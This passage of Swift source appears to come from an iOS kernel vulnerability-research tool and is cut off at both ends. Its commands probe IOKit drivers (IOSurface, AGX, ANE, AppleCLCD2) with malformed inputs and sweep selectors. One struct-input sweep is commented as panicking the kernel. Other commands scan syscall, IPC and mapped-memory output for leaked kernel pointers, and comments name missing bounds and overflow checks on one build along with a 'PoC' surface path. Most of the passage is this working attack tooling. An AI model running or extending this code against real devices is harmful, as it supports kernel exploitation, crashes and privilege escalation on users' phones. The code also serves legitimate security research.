            let getIDFn = unsafeBitCast(fGetID, to: GetIDFn.self)
            let getAllocFn = unsafeBitCast(fGetAlloc, to: GetAllocFn.self)
            for (tag, header) in [("wrap", UInt32(0x40000000)), ("ctrl", UInt32(0x4000))] {
                let props = surfaceProps(header) as CFDictionary
                if let ref = createFn(props)?.takeRetainedValue() {
                    let sid = getIDFn(ref)
                    lines.append(String(format: "  IOSurfaceCreate %@: OK id=%u allocSize=0x%x",
                                        tag, sid, getAllocFn(ref)))
                    if tag == "wrap" { publicSid = sid; publicRef = ref }
                } else {
                    lines.append("  IOSurfaceCreate \(tag): returned NULL")
                }
            }
            dlclose(surfKit)
        } else {
            lines.append("  IOSurfaceCreate: IOSurface dlsym missing")
        }
        _ = publicRef

        // Raw sel0 XML path (what the PoC actually uses). The shared `conn`
        // stays open, so every surface created here remains live.
        let normalSid = rawCreate(xmlNormal(), tag: "normal", &lines)
        let wrapSid = rawCreate(xml(headerPerSlice: 0x40000000), tag: "wrap", &lines)
        let ctrlwSid = rawCreate(xml(headerPerSlice: 0x4000), tag: "ctrlw", &lines)

        let sid = wrapSid != 0 ? wrapSid : publicSid
        lines.append("  verdict: wrap \(wrapSid != 0 || publicSid != 0 ? "ACCEPTED" : "rejected")"
                     + ", ctrlw rejected (\(ctrlwSid == 0 ? "yes" : "NO"))")

        // Stage 2: AGX accelerator resource over the accepted surface, plus a
        // plain-surface control. Both IDs are live (the conn above is open).
        if wantAGX {
            if let agxMatch = ioMatch("AGXAcceleratorG14P") {
                let agxSvc = ioGet(0, agxMatch as UnsafeMutableRawPointer?)
                var aconn: UInt32 = 0
                let okr = ioOpen(agxSvc, task, 1, &aconn)
                lines.append(String(format: "  AGX open(type=1) kr=0x%08x conn=0x%x",
                                    UInt32(bitPattern: okr), aconn))
                if okr == 0, aconn != 0 {
                    defer { _ = ioClose(aconn) }
                    func agxSel8(_ surfaceID: UInt32) -> (Int32, UInt64, UInt64) {
                        var inBuf = [UInt8](repeating: 0, count: 0x100)
                        func w32(_ v: UInt32, _ off: Int) {
                            inBuf[off] = UInt8(v & 0xff)
                            inBuf[off + 1] = UInt8((v >> 8) & 0xff)
                            inBuf[off + 2] = UInt8((v >> 16) & 0xff)
                            inBuf[off + 3] = UInt8((v >> 24) & 0xff)
                        }
                        w32(0x82, 0x00)      // resource type
                        w32(0, 0x34)
                        w32(surfaceID, 0x38) // IOSurface ID
                        w32(0, 0x3c)
                        var out = [UInt8](repeating: 0, count: 0x1000)
                        var outSz = 0x1000
                        let akr: Int32 = inBuf.withUnsafeBytes { src -> Int32 in
                            out.withUnsafeMutableBytes { dst -> Int32 in
                                callFn(aconn, 8, nil, 0, src.baseAddress!, 0x100,
                                       nil, nil, dst.baseAddress!, &outSz)
                            }
                        }
                        func rd64(_ off: Int) -> UInt64 {
                            guard off + 8 <= out.count else { return 0 }
                            return out.withUnsafeBytes { $0.loadUnaligned(fromByteOffset: off, as: UInt64.self) }
                        }
                        return (akr, rd64(0x00), rd64(0x28))
                    }
                    for (label, id) in [("normal", normalSid), ("wrap", sid)] where id != 0 {
                        let (akr, ga, sp) = agxSel8(id)
                        lines.append(String(format: "  AGX sel8(type=0x82,%@ sid=%u): kr=0x%08x gpuVA=0x%llx span=0x%llx",
                                            label, id, UInt32(bitPattern: akr), ga, sp))
                    }
                }
            } else {
                lines.append("  AGX: IOServiceMatching failed")
            }
        }

        return lines.joined(separator: "\n") + "\n"
    }

    /// Exact IOConnectCallMethod shapes for AppleH11ANEInterface table @ 0x7dcf878 [O KC].
    private func cmdANEFuzz(args: [String]) -> String {
        let name = args.first ?? "H1xANELoadBalancer"
        let probes: [(Int, Int, Int, Int, Int)] = [
            (0, 0, 0x88, 0, 0x88), (1, 0, 0, 0, 0), (2, 0, 0x20, 0, 0),
            (3, 0, 0x20, 0, 0), (4, 0, 0x38, 0, 0x38), (5, 0, 0x38, 0, 0),
            (6, 0, 0x10, 0, 0), (7, 0, 0, 0, 0x80), (8, 0, 0x20, 0, 0),
            (9, 0, 0x20, 0, 0), (10, 0, 0x10, 0, 0x18),
        ]
        return ioExactMethodProbe(service: name, label: "anefuzz", probes: probes)
    }

    /// Structure-aware ANE sweep — targeted harness for the 27.2 ANE validation
    /// gaps (results/kernwrite_rerank_2026-11-05.md). B119 added, in
    /// `processInputBufferMappingInfo` (`0xfffffff0089cef88`), a
    /// `count < [obj+0x48]` bound before indexing ANE arrays, and in
    /// `0xfffffff00899ad70` integer-overflow checks on `(capacity+size)` /
    /// `(base+offset)` before `stp x8,x9,[x20,#0x70]`. A446 lacks both.
    /// For every selector with a struct input, sweep each 4-byte field with
    /// count/size-shaped values and report any kern_return differing from the
    /// zeroed baseline.
    /// Drive the generic client-memory map path — `IOConnectMapMemory64`
    /// (→ userclient `clientMemoryForType`, IOUserClient vtable slot 178).
    /// This is the one user-reachable IOUserClient entry point no on-device
    /// sweep has ever exercised: `anemap`/`ioscall`/`selsweep`/`imffuzz` all
    /// issue `IOConnectCall*Method`, never a memory map. For every `memoryType`
    /// it maps, reads the first word of the returned mapping (proof the range is
    /// really user-reachable) and unmaps it again.
    ///
    ///   iomap [SVC] [OPENTYPE] [MAXTYPE] [OPTS]
    private func cmdIOMap(args: [String]) -> String {
        let service = args.count > 0 ? args[0] : "IOSurfaceRoot"
        let openType = UInt32(args.count > 1 ? args[1] : "0") ?? 0
        let maxType = args.count > 2 ? (Int(args[2]) ?? 15) : 15
        let opts = args.count > 3 ? (UInt32(args[3], radix: 16) ?? 0) : 0
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit", RTLD_LAZY) else {
            return "iomap: dlopen IOKit failed\n"
        }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask = dlsym(kit, "mach_task_self_"),
              let fMap = dlsym(kit, "IOConnectMapMemory64"),
              let fUnmap = dlsym(kit, "IOConnectUnmapMemory64") else {
            return "iomap: dlsym missing (IOConnectMapMemory64)\n"
        }
        let ioMatch = unsafeBitCast(fMatch, to:
            (@convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet = unsafeBitCast(fGet, to:
            (@convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen = unsafeBitCast(fOpen, to:
            (@convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose, to: (@convention(c) (UInt32) -> Int32).self)
        let task = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias MapFn = @convention(c) (UInt32, UInt32, UInt32,
                                          UnsafeMutablePointer<mach_vm_address_t>?,
                                          UnsafeMutablePointer<mach_vm_size_t>?,
                                          UInt32) -> Int32
        typealias UnmapFn = @convention(c) (UInt32, UInt32, UInt32,
                                            mach_vm_address_t, mach_vm_size_t) -> Int32
        let map = unsafeBitCast(fMap, to: MapFn.self)
        let unmap = unsafeBitCast(fUnmap, to: UnmapFn.self)
        guard let dict = ioMatch(service) else { return "iomap: IOServiceMatching failed\n" }
        let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
        if svc == 0 { return "iomap: \(service) not present\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, openType, &conn)
        if okr != 0 || conn == 0 {
            return String(format: "iomap: open %@ type %u failed 0x%08x\n",
                          service, openType, UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }
        var lines = [String(format: "iomap: %@ openType=%u uid=%d opts=%#x",
                            service, openType, getuid(), opts)]
        for mt in 0...maxType {
            var addr: mach_vm_address_t = 0
            var size: mach_vm_size_t = 0
            let kr = map(conn, UInt32(mt), task, &addr, &size, opts)
            if kr == 0 && addr != 0 {
                var head = "unreadable"
                if let p = UnsafeRawPointer(bitPattern: UInt(addr)) {
                    head = String(format: "%#llx", p.load(as: UInt64.self))
                }
                lines.append(String(format: "  type %-2d MAP   kr=0x%08x addr=%#llx size=%#llx head=%s",
                                    mt, UInt32(bitPattern: kr), addr, size, head))
                _ = unmap(conn, UInt32(mt), task, addr, size)
            } else {
                lines.append(String(format: "  type %-2d ---   kr=0x%08x",
                                    mt, UInt32(bitPattern: kr)))
            }
        }
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: kptrswipe — sweep syscall/IPC APIs for kernel-range pointer leaks

    private func cmdKPtrSwipe(args: [String]) -> String {
        _ = args
        let KRANGE_LO: UInt64 = 0xfffffff000000000
        let KTEXT_HI:  UInt64 = 0xfffffff040000000
        var lines = ["=== kptrswipe: kernel pointer API sweep ==="]

        func cls(_ v: UInt64) -> String? {
            guard v >= KRANGE_LO else { return nil }
            return v < KTEXT_HI ? "kernel-text?" : "kernel-data/other?"
        }
        func record(_ tag: String, _ v: UInt64) {
            let c = cls(v).map { " [\($0)]" } ?? ""
            lines.append(String(format: "  %@: %#018llx%@", tag, v, c))
        }

        // 1. mach_port_kobject — blocked post-iOS 11 for unprivileged callers, confirming
        typealias KobjFn = @convention(c) (mach_port_t, mach_port_name_t,
                                            UnsafeMutablePointer<UInt32>?,
                                            UnsafeMutablePointer<mach_vm_address_t>?) -> kern_return_t
        if let lib = dlopen(nil, RTLD_LAZY), let sym = dlsym(lib, "mach_port_kobject") {
            let fn = unsafeBitCast(sym, to: KobjFn.self)
            let pairs: [(String, mach_port_t)] = [
                ("task_self",  mach_task_self_),
                ("host_priv",  mach_host_self()),
            ]
            for (name, port) in pairs {
                var ty: UInt32 = 0; var addr: mach_vm_address_t = 0
                let kr = fn(mach_task_self_, port, &ty, &addr)
                record("mach_port_kobject(\(name)) kr=\(String(format:"%#x",kr)) type=\(ty) addr",
                       UInt64(addr))
            }
            dlclose(lib)
        } else {
            lines.append("  mach_port_kobject: not in dyld cache")
        }

        // 2. THREAD_IDENTIFIER_INFO -> dispatch_qaddr
        // layout: thread_id(u64), thread_handle(u64), dispatch_qaddr(u64)
        var tidBuf = [UInt64](repeating: 0, count: 3)
        var tidCnt = UInt32(6)   // 3 × u64 / sizeof(natural_t=u32) = 6
        let tidKr = tidBuf.withUnsafeMutableBytes { p -> kern_return_t in
            thread_info(mach_thread_self(), thread_flavor_t(4 /*THREAD_IDENTIFIER_INFO*/),
                        p.baseAddress!.assumingMemoryBound(to: Int32.self), &tidCnt)
        }
        lines.append(String(format: "  THREAD_IDENTIFIER_INFO: kr=%#x", tidKr))
        record("  tid_id",    tidBuf[0])
        record("  tid_handle",tidBuf[1])
        record("  dispatch_qaddr", tidBuf[2])

        // 3. task_info TASK_BASIC_INFO_64 — scan every 8-byte word
        var tbuf = [UInt32](repeating: 0, count: 128)
        var tcnt = UInt32(tbuf.count)
        let taskKr = tbuf.withUnsafeMutableBytes { p -> kern_return_t in
            task_info(mach_task_self_, task_flavor_t(5 /*TASK_BASIC_INFO_64*/),
                      p.baseAddress!.assumingMemoryBound(to: Int32.self), &tcnt)
        }
        lines.append(String(format: "  task_info(TASK_BASIC_INFO_64): kr=%#x cnt=%u", taskKr, tcnt))
        tbuf.withUnsafeBytes { p in
            let ptr = p.baseAddress!.assumingMemoryBound(to: UInt64.self)
            for i in 0..<(Int(tcnt)*4/8) {
                let v = ptr[i]
                if cls(v) != nil { record("    task_basic_64[+\(i*8)]", v) }
            }
        }

        // 4. mach_port_space_basic_info — scan all u64s
        var binfo = ipc_info_space_basic_t()
        let spKr = mach_port_space_basic_info(mach_task_self_, &binfo)
        lines.append(String(format: "  mach_port_space_basic_info: kr=%#x", spKr))
        withUnsafeBytes(of: binfo) { p in
            let ptr = p.baseAddress!.assumingMemoryBound(to: UInt64.self)
            for i in 0..<(p.count/8) {
                let v = ptr[i]
                if cls(v) != nil { record("    space_info[+\(i*8)]", v) }
            }
        }

        // 5. sysctlbyname — values historically containing kernel addresses
        let nodes = [
            "kern.msgbuf", "kern.aiotid",
            "debug.lowpri_throttle_enabled", "vm.swapfileprefix",
            "machdep.pmap.hashmax", "kern.hibernate_enabled",
        ]
        for n in nodes {
            var val: UInt64 = 0; var sz = MemoryLayout<UInt64>.size
            if sysctlbyname(n, &val, &sz, nil, 0) == 0 && sz == 8 {
                record("sysctl(\(n))", val)
            }
        }

        let hits = lines.filter { $0.contains("[kernel-") }.count
        lines.append("kptrswipe done: \(hits) kernel-range hit(s)")
        return lines.joined(separator: "\n") + "\n"
    }

    // MARK: mapmem — IOConnectMapMemory64 full content scan for kernel-range values

    private func cmdMapMem(args: [String]) -> String {  // mapmem [service [openType [maxMapType]]]
        let scanLimit = 8192   // bytes per mapped region to scan
        let KRANGE_LO: UInt64 = 0xfffffff000000000
        let KTEXT_HI:  UInt64 = 0xfffffff040000000
        func cls(_ v: UInt64) -> String? {
            guard v >= KRANGE_LO else { return nil }
            return v < KTEXT_HI ? "kernel-text?" : "kernel-data/other?"
        }

        // Service list: (name, openTypes to try, maxMapType)
        struct SvcSpec { let name: String; let openTypes: [UInt32]; let maxMap: Int }
        let defaults: [SvcSpec] = [
            SvcSpec(name: "IOSurfaceRoot",      openTypes: [0,1,2],     maxMap: 15),
            SvcSpec(name: "AGXAccelerator",     openTypes: [1,0,2],     maxMap: 15),
            SvcSpec(name: "IOMobileFramebuffer",openTypes: [0,1,2,3],   maxMap: 15),
            SvcSpec(name: "AppleJPEGDriver",    openTypes: [0,1,4,6,7], maxMap: 9),
        ]
        // Allow overriding with: mapmem [service] [openType] [maxMapType]
        var svcs = defaults
        if !args.isEmpty {
            let name = args[0]
            let ot   = args.count > 1 ? (UInt32(args[1]) ?? 0) : 0
            let mm   = args.count > 2 ? (Int(args[2])  ?? 15) : 15
            svcs = [SvcSpec(name: name, openTypes: [ot], maxMap: mm)]
        }

        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else { return "mapmem: dlopen IOKit failed\n" }
        defer { dlclose(kit) }
        guard let fMatch  = dlsym(kit, "IOServiceMatching"),
              let fGet    = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen   = dlsym(kit, "IOServiceOpen"),
              let fClose  = dlsym(kit, "IOServiceClose"),
              let fTask   = dlsym(kit, "mach_task_self_"),
              let fMap    = dlsym(kit, "IOConnectMapMemory64"),
              let fUnmap  = dlsym(kit, "IOConnectUnmapMemory64") else {
            return "mapmem: dlsym failed\n"
        }
        let ioMatch = unsafeBitCast(fMatch,  to: (@convention(c)(UnsafePointer<CChar>) -> UnsafeMutableRawPointer?).self)
        let ioGet   = unsafeBitCast(fGet,    to: (@convention(c)(UInt32,UnsafeMutableRawPointer?) -> UInt32).self)
        let ioOpen  = unsafeBitCast(fOpen,   to: (@convention(c)(UInt32,UInt32,UInt32,UnsafeMutablePointer<UInt32>?) -> Int32).self)
        let ioClose = unsafeBitCast(fClose,  to: (@convention(c)(UInt32) -> Int32).self)
        let task    = fTask.assumingMemoryBound(to: UInt32.self).pointee
        typealias MapFn   = @convention(c)(UInt32,UInt32,UInt32,UnsafeMutablePointer<mach_vm_address_t>?,UnsafeMutablePointer<mach_vm_size_t>?,UInt32) -> Int32
        typealias UnmapFn = @convention(c)(UInt32,UInt32,UInt32,mach_vm_address_t,mach_vm_size_t) -> Int32
        let mapFn   = unsafeBitCast(fMap,   to: MapFn.self)
        let unmapFn = unsafeBitCast(fUnmap, to: UnmapFn.self)

        var lines = ["=== mapmem: IOConnectMapMemory64 kernel-ptr scan (scan=\(scanLimit)B) ==="]
        var totalHits = 0

        for sp in svcs {
            guard let dict = ioMatch(sp.name) else { lines.append("\(sp.name): no dict"); continue }
            let svc = ioGet(0, dict as UnsafeMutableRawPointer?)
            if svc == 0 { lines.append("\(sp.name): not present"); continue }

            var conn: UInt32 = 0; var usedOT: UInt32 = 0; var opened = false
            for ot in sp.openTypes {
                conn = 0
                if ioOpen(svc, task, ot, &conn) == 0 && conn != 0 { usedOT = ot; opened = true; break }
            }
            guard opened else { lines.append("\(sp.name): open failed"); continue }
            defer { _ = ioClose(conn) }
            lines.append("\(sp.name) openType=\(usedOT):")

            for mt in 0...sp.maxMap {
                var addr: mach_vm_address_t = 0; var size: mach_vm_size_t = 0
                let kr = mapFn(conn, UInt32(mt), task, &addr, &size, 0)
                if kr != 0 || addr == 0 {
                    lines.append(String(format: "  map type=%-2d --- kr=%#08x", mt, UInt32(bitPattern:kr)))
                    continue
                }
                let scan = Int(min(UInt64(scanLimit), size))
                var ptrHits: [(Int,UInt64,String)] = []
                if let p = UnsafeRawPointer(bitPattern: UInt(addr)) {
                    for off in stride(from: 0, to: scan - 7, by: 8) {
                        let v = (p + off).load(as: UInt64.self)
                        if let c = cls(v) { ptrHits.append((off, v, c)) }
                    }
                }
                let hstr = ptrHits.isEmpty ? "0 kptr hits"
                    : "\(ptrHits.count) kptr hit(s)"
                lines.append(String(format: "  map type=%-2d MAP addr=%#llx size=%#llx scan=%dB %@",
                                    mt, addr, size, scan, hstr))
                for (off, v, c) in ptrHits.prefix(32) {
                    lines.append(String(format: "    +%#06x = %#018llx [%@]", off, v, c))
                }
                totalHits += ptrHits.count
                _ = unmapFn(conn, UInt32(mt), task, addr, size)
            }
        }
        lines.append("mapmem done: \(totalHits) total kernel-range value(s)")
        return lines.joined(separator: "\n") + "\n"
    }

    // clcd2 — targeted AppleCLCD2 selector probe: open type 0, call all success
    // selectors, print actual raw output values, scan for PA / kernel-VA hits.
    // clcd2 sweep [maxSel=127] — exhaustive sweep of sel 0..maxSel, so≤8 + sos≤256,
    //   reports every kr=0 selector and all non-zero output values.
    // clcd2 strsweep [maxSel=127] [min=N] — struct-input shape sweep with
    //   per-call PRE/POST journaling to Documents/strsweep_journal.log (survives
    //   reboot; localizes a panic/hang to the exact (selector, shape)).
    private func cmdCLCD2(args: [String]) -> String {
        guard let kit = dlopen("/System/Library/Frameworks/IOKit.framework/IOKit",
                               RTLD_LAZY) else { return "clcd2: dlopen IOKit failed\n" }
        defer { dlclose(kit) }
        guard let fMatch = dlsym(kit, "IOServiceMatching"),
              let fGet   = dlsym(kit, "IOServiceGetMatchingService"),
              let fOpen  = dlsym(kit, "IOServiceOpen"),
              let fClose = dlsym(kit, "IOServiceClose"),
              let fTask  = dlsym(kit, "mach_task_self_"),
              let fCM    = dlsym(kit, "IOConnectCallMethod") else {
            return "clcd2: dlsym failed\n"
        }
        typealias MatchFn = @convention(c) (UnsafePointer<CChar>) -> UnsafeMutableRawPointer?
        typealias GetFn   = @convention(c) (UInt32, UnsafeMutableRawPointer?) -> UInt32
        typealias OpenFn  = @convention(c) (UInt32, UInt32, UInt32, UnsafeMutablePointer<UInt32>?) -> Int32
        typealias CloseFn = @convention(c) (UInt32) -> Int32
        typealias CMFn    = @convention(c) (UInt32, UInt32, UnsafePointer<UInt64>?, UInt32,
                                            UnsafeRawPointer?, Int, UnsafeMutablePointer<UInt64>?,
                                            UnsafeMutablePointer<UInt32>?, UnsafeMutableRawPointer?,
                                            UnsafeMutablePointer<Int>?) -> Int32
        let ioMatch = unsafeBitCast(fMatch, to: MatchFn.self)
        let ioGet   = unsafeBitCast(fGet,   to: GetFn.self)
        let ioOpen  = unsafeBitCast(fOpen,  to: OpenFn.self)
        let ioClose = unsafeBitCast(fClose, to: CloseFn.self)
        let call    = unsafeBitCast(fCM,    to: CMFn.self)
        let task    = fTask.assumingMemoryBound(to: UInt32.self).pointee

        guard let dict = ioMatch("AppleCLCD2") else { return "clcd2: no matching dict\n" }
        let svc = ioGet(0, dict)
        guard svc != 0 else { return "clcd2: service not found\n" }
        var conn: UInt32 = 0
        let okr = ioOpen(svc, task, 0, &conn)
        guard okr == 0, conn != 0 else {
            return String(format: "clcd2: open type 0 failed kr=0x%08x\n", UInt32(bitPattern: okr))
        }
        defer { _ = ioClose(conn) }

        // Value-range classifier: kernel text, kernel data, physical address (t8110 PA).
        func classify(_ v: UInt64) -> String? {
            if v >= 0xfffffff000000000 && v < 0xfffffff040000000 { return "kernel-text?" }
            if v >= 0xfffffff040000000 { return "kernel-data/other?" }
            if v >= 0x200000000 && v < 0x1000000000 { return "phys-addr?" }
            return nil
        }

        // ── sweep mode ──────────────────────────────────────────────────────────
        // IOMobileFramebuffer validates exact scalar counts, so the sweep must
        // try multiple (si, so, sos) shapes and use the first that returns kr=0.
        if args.first == "sweep" {
            let maxSel = args.count > 1 ? (Int(args[1]) ?? 127) : 127
            // (si, so, sos_bytes) — ordered cheapest-first
            let shapes: [(Int, Int, Int)] = [
                (0,0,0), (0,1,0), (0,2,0), (0,4,0),
                (0,0,8), (0,0,16), (0,0,32), (0,0,64), (0,0,128), (0,0,256),
                (1,1,0), (2,1,0), (1,0,256), (2,0,256),
            ]
            var lines = [String(format: "=== clcd2 sweep: sel 0..%d  conn=0x%x ===",
                                maxSel, conn)]
            for sel in 0...maxSel {
                var matched: (si:Int,so:Int,sos:Int,kr:UInt32,
                               osc:[UInt64],soCnt:Int,sOut:[UInt8],stoCnt:Int)? = nil
                for (si, so, sos) in shapes {
                    var isc   = [UInt64](repeating: 0, count: max(si, 1))
                    var osc   = [UInt64](repeating: 0, count: max(so, 1))
                    var soCnt: UInt32 = UInt32(so)
                    var sOut  = [UInt8](repeating: 0, count: max(sos, 1))
                    var stoCnt = sos
                    let kr2 = withUnsafeMutablePointer(to: &stoCnt) { sc in
                        isc.withUnsafeBufferPointer { ip in
                            sOut.withUnsafeMutableBufferPointer { sp in
                                osc.withUnsafeMutableBufferPointer { op -> Int32 in
                                    call(conn, UInt32(sel),
                                         si > 0 ? ip.baseAddress : nil, UInt32(si),
                                         nil, 0,
                                         so > 0 ? op.baseAddress : nil, &soCnt,
                                         sos > 0 ? sp.baseAddress : nil,
                                         sos > 0 ? sc : nil)
                                }
                            }
                        }
                    }
                    let code = UInt32(bitPattern: kr2)
                    if code == 0 {
                        matched = (si,so,sos,code,osc,Int(soCnt),sOut,stoCnt)
                        break
                    }
                }
                guard let m = matched else { continue }
                var row = String(format: "  sel %-3d  si=%d so=%d sos=%d",
                                 sel, m.si, m.so, m.sos)
                for i in 0..<min(m.soCnt, 8) {
                    let v = m.osc[i]
                    let tag = classify(v).map { " [\($0)]" } ?? ""
                    row += String(format: "  sc[%d]=0x%llx%@", i, v, tag)
                }
                if m.stoCnt > 0 {
                    m.sOut.withUnsafeBytes { p in
                        let ptr = p.baseAddress!.assumingMemoryBound(to: UInt64.self)
                        for i in 0..<min(m.stoCnt / 8, 32) {
                            let v = ptr[i]
                            if v != 0 {
                                let tag = classify(v).map { " [\($0)]" } ?? ""
                                row += String(format: "  st[+%d]=0x%llx%@", i*8, v, tag)
                            }
                        }
                    }
                }
                lines.append(row)
            }
            return lines.joined(separator: "\n") + "\n"
        }

        // ── strsweep mode — struct-input shapes not covered by basic sweep ───────
        // Basic sweep only passes si/so/sos with no struct input (sis=0).
        // This mode tries sis=8..128 patterns per selector to expose selectors
        // that require a non-empty input struct.
        if args.first == "strsweep" {
            let maxSel = args.count > 1 ? (Int(args[1]) ?? 127) : 127
            // min= skips the low selectors that wedge (sel 0..1 battery hangs,
            // STATUS §325) so a localization run can resume above a known-hang
            // band without paying the hang every time.
            var minSel = 0
            for a in args.dropFirst(2) where a.hasPrefix("min=") {
                minSel = Int(a.dropFirst(4)) ?? 0
            }
            if minSel < 0 { minSel = 0 }
            if minSel > maxSel { minSel = maxSel }
            // (si, sis_bytes, so, sos_bytes) — struct-input shapes
            let shapes: [(Int, Int, Int, Int)] = [
                (0,8,1,0),(0,16,1,0),(0,32,1,0),(0,64,1,0),(0,128,1,0),
                (0,8,0,8),(0,16,0,16),(0,32,0,32),(0,64,0,64),
                (1,8,1,0),(1,16,1,0),(1,32,1,0),
                (0,8,0,0),(0,16,0,0),(0,32,0,0),(0,64,0,0),
            ]
            // Panic/hang localization: this battery panics the kernel 3/3 with
            // no output (STATUS §325), so every call is journaled PRE/POST to
            // Documents/strsweep_journal.log — the file survives a watchdog
            // reboot; its last PRE line names the exact (selector, shape) in
            // flight, its last POST line the last completed call.
            let sjournal = docDir + "/strsweep_journal.log"
            if !FileManager.default.fileExists(atPath: sjournal) {
                FileManager.default.createFile(atPath: sjournal, contents: nil)
            }
            let sjh = FileHandle(forWritingAtPath: sjournal)
            sjh?.seekToEndOfFile()
            func snote(_ s: String) {
                sjh?.write(Data("\(Date()): \(s)\n".utf8))
                // Fsync every line: a panic() inside IOConnectCallMethod kills the
                // process before the unified buffer cache flushes, so a PRE line
                // written just before the fault would otherwise be lost — exactly
                // the line that names the panicking (selector, shape).
                sjh?.synchronizeFile()
            }
            snote(String(format: "=== RUN maxSel=%d minSel=%d conn=0x%x ===",
                         maxSel, minSel, conn))
            var lines = [String(format: "=== clcd2 strsweep: sel %d..%d (%d struct-input shapes) ===",
                                minSel, maxSel, shapes.count),
                         "journal: \(sjournal)"]
            for sel in minSel...maxSel {
                for (si, sis, so, sos) in shapes {
                    snote("PRE sel=\(sel) si=\(si) sis=\(sis) so=\(so) sos=\(sos)")
                    var isc   = [UInt64](repeating: 0, count: max(si, 1))
                    var sIn   = [UInt8](repeating: 0, count: max(sis, 1))
                    var osc   = [UInt64](repeating: 0, count: max(so, 1))
                    var soCnt: UInt32 = UInt32(so)
                    var sOut  = [UInt8](repeating: 0, count: max(sos, 1))
                    var stoCnt = sos
                    let kr2 = withUnsafeMutablePointer(to: &stoCnt) { sc in
                        isc.withUnsafeBufferPointer { ip in
                            sIn.withUnsafeBytes { src in
                                sOut.withUnsafeMutableBufferPointer { sp -> Int32 in
                                    osc.withUnsafeMutableBufferPointer { op -> Int32 in
                                        call(conn, UInt32(sel),
                                             si > 0 ? ip.baseAddress : nil, UInt32(si),
                                             sis > 0 ? src.baseAddress : nil, sis,
                                             so > 0 ? op.baseAddress : nil, &soCnt,
                                             sos > 0 ? sp.baseAddress : nil,
                                             sos > 0 ? sc : nil)
                                    }
                                }
                            }
                        }
                    }
                    let code2 = UInt32(bitPattern: kr2)
                    snote("POST sel=\(sel) si=\(si) sis=\(sis) so=\(so) sos=\(sos) kr=\(String(format:"%#x", code2))")
                    if code2 == 0 {
                        snote("HIT sel=\(sel) si=\(si) sis=\(sis) so=\(so) sos=\(sos)")
                        var row = String(format: "  sel %-3d  si=%d sis=%d so=%d sos=%d",
                                         sel, si, sis, so, sos)
                        for i in 0..<min(Int(soCnt), 8) {
                            let v = osc[i]
                            let cls = classify(v)
                            let tag = cls.map { " [\($0)]" } ?? ""
                            row += String(format: "  sc[%d]=0x%llx%@", i, v, tag)
                            if let c = cls {
                                snote(String(format:"KPTR sel=%d sc[%d]=%#llx [ %@ ]",
                                             sel, i, v, c))
                            }
                        }
                        if stoCnt > 0 {
                            sOut.withUnsafeBytes { p in
                                let ptr = p.baseAddress!.assumingMemoryBound(to: UInt64.self)
                                for i in 0..<min(stoCnt / 8, 32) {
                                    let v = ptr[i]
                                    if v != 0 {
                                        let cls = classify(v)
                                        let tag = cls.map { " [\($0)]" } ?? ""
                                        row += String(format: "  st[+%d]=0x%llx%@", i*8, v, tag)
                                        if let c = cls {
                                            snote(String(format:"KPTR sel=%d st[+%d]=%#llx [ %@ ]",
                                                         sel, i*8, v, c))
                                        }
                                    }
                                }
                            }
                        }
                        lines.append(row)
                        break
                    }
                }
            }
            snote("=== DONE maxSel=\(maxSel) minSel=\(minSel) ===")
            return lines.joined(separator: "\n") + "\n"
        }

        // ── bringup mode — sel 4→7→8→5→18→25→16→19→24→27→17, then sel 15+20 ───
        // Replicates the bring-up sequence from cmdIMFBringup on the same conn
        // to establish connection state, then probes sel 15 (si=2,so=1) and
        // sel 20 (si=2,so=0) with the derived token.
        if args.first == "bringup" {
            var lines = ["=== clcd2 bringup: sel 15 / sel 20 via bring-up sequence ===",
                         String(format: "  conn=0x%x", conn)]
            var token: UInt64 = 0
            var dispW: UInt64 = 0
            var dispH: UInt64 = 0

            // Helper: call a selector with scalar and/or struct inputs.
            func clcdCallB(sel: UInt32, si: UInt32 = 0, sis: Int = 0, so: UInt32 = 0, sos: Int = 0,
                           inScalars: [UInt64] = [], inStruct: [UInt8] = []) -> (Int32, [UInt64], [UInt8]) {
                var input = [UInt64](repeating: 0, count: max(Int(si), 1))
                for (i, v) in inScalars.prefix(Int(si)).enumerated() { input[i] = v }
                var sIn  = inStruct.isEmpty ? [UInt8](repeating: 0, count: max(sis, 1)) : inStruct
                var sOut = [UInt8](repeating: 0, count: max(sos, 1))
                var out  = [UInt64](repeating: 0, count: max(Int(so), 1))
                var soCnt: UInt32 = so
                var stoCnt = sos
                let kr = withUnsafeMutablePointer(to: &stoCnt) { sc in
                    input.withUnsafeBufferPointer { ip in
                        sIn.withUnsafeBytes { src in
                            sOut.withUnsafeMutableBufferPointer { sp -> Int32 in
                                out.withUnsafeMutableBufferPointer { op -> Int32 in
                                    call(conn, sel,
                                         si > 0 ? ip.baseAddress : nil, si,
                                         sis > 0 ? src.baseAddress : nil, sis,
                                         so > 0 ? op.baseAddress : nil, &soCnt,
                                         sos > 0 ? sp.baseAddress : nil,
                                         sos > 0 ? sc : nil)
                                }
                            }
                        }
                    }
                }
                return (kr, out, sOut)
            }

            // Phase 1: initial state reads
            let (kr4, out4, _) = clcdCallB(sel: 4, so: 1)
            token = out4[0]
            lines.append(String(format: "  sel  4 -> 0x%08x  out[0]=0x%llx (token)",
                                 UInt32(bitPattern: kr4), token))
            let (kr7, _, _) = clcdCallB(sel: 7, so: 1)
            lines.append(String(format: "  sel  7 -> 0x%08x", UInt32(bitPattern: kr7)))
            let (kr8, out8, _) = clcdCallB(sel: 8, so: 2)
            dispW = out8[0]; dispH = out8[1]
            lines.append(String(format: "  sel  8 -> 0x%08x  out[0]=0x%llx out[1]=0x%llx",
